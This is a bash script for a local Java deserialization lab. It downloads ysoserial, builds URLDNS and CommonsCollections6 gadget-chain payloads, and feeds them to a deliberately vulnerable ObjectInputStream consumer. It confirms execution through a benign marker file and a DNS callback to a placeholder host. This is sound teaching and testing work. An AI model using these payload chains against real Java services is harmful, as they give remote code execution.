#!/usr/bin/env bash
# Local Java deserialization lab. Generates ysoserial payloads and feeds them to
# a minimal ObjectInputStream consumer. Writes only marker.txt in this folder.
set -euo pipefail
cd "$(dirname "$0")"

JAR="${YSOSERIAL_JAR:-ysoserial-all.jar}"
if [ ! -f "$JAR" ]; then
  echo "[*] downloading ysoserial-all.jar (59 MB)"
  curl -L --fail -o "$JAR" \
    https://github.com/frohoff/ysoserial/releases/download/v0.0.6/ysoserial-all.jar
fi

case "$(uname -s)" in
  MINGW*|MSYS*|CYGWIN*) SEP=';'; TESTCMD='cmd /c echo pwned> marker.txt' ;;
  *) SEP=':'; TESTCMD='touch marker.txt' ;;
esac

FLAGS=(--add-opens java.base/java.net=ALL-UNNAMED
       --add-opens java.base/java.util=ALL-UNNAMED
       --add-opens java.base/java.lang=ALL-UNNAMED
       --add-opens java.base/java.lang.reflect=ALL-UNNAMED
       --add-opens java.base/java.lang.invoke=ALL-UNNAMED)

echo "[*] compiling consumer"
javac Vuln.java

rm -f marker.txt urldns.bin cc6.bin
echo "[*] generating URLDNS"
java "${FLAGS[@]}" -jar "$JAR" URLDNS "http://oob.example.test/x" > urldns.bin
echo "[*] generating CommonsCollections6"
java "${FLAGS[@]}" -jar "$JAR" CommonsCollections6 "$TESTCMD" > cc6.bin

echo "[*] payload headers"
for f in urldns.bin cc6.bin; do
  printf '    %s %s bytes, header ' "$f" "$(wc -c < "$f" | tr -d ' ')"
  od -An -tx1 -N4 "$f" | tr -d ' \n'
  printf '\n'
done

echo "[*] consuming URLDNS (no command expected)"
java "${FLAGS[@]}" -cp ".${SEP}${JAR}" Vuln urldns.bin

echo "[*] consuming CommonsCollections6 (marker expected)"
java "${FLAGS[@]}" -cp ".${SEP}${JAR}" Vuln cc6.bin
sleep 1
if [ -f marker.txt ]; then
  echo "[ok] marker: $(cat marker.txt)"
else
  echo "[fail] marker not created"
  exit 1
fi
